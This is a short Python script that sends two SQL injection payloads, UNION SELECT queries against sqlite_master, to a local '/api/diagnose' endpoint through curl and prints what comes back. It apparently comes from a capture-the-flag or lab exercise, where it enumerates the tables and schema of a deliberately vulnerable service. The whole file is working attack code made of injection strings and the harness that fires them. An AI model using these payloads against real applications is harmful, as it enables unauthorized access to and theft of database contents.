import subprocess
import urllib.parse

# Check if there are any other tables or objects
tests = [
    "idonotexist' UNION SELECT GROUP_CONCAT(type || ':' || name, '||') FROM sqlite_master--",
    "idonotexist' UNION SELECT GROUP_CONCAT(sql, '||') FROM sqlite_master--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

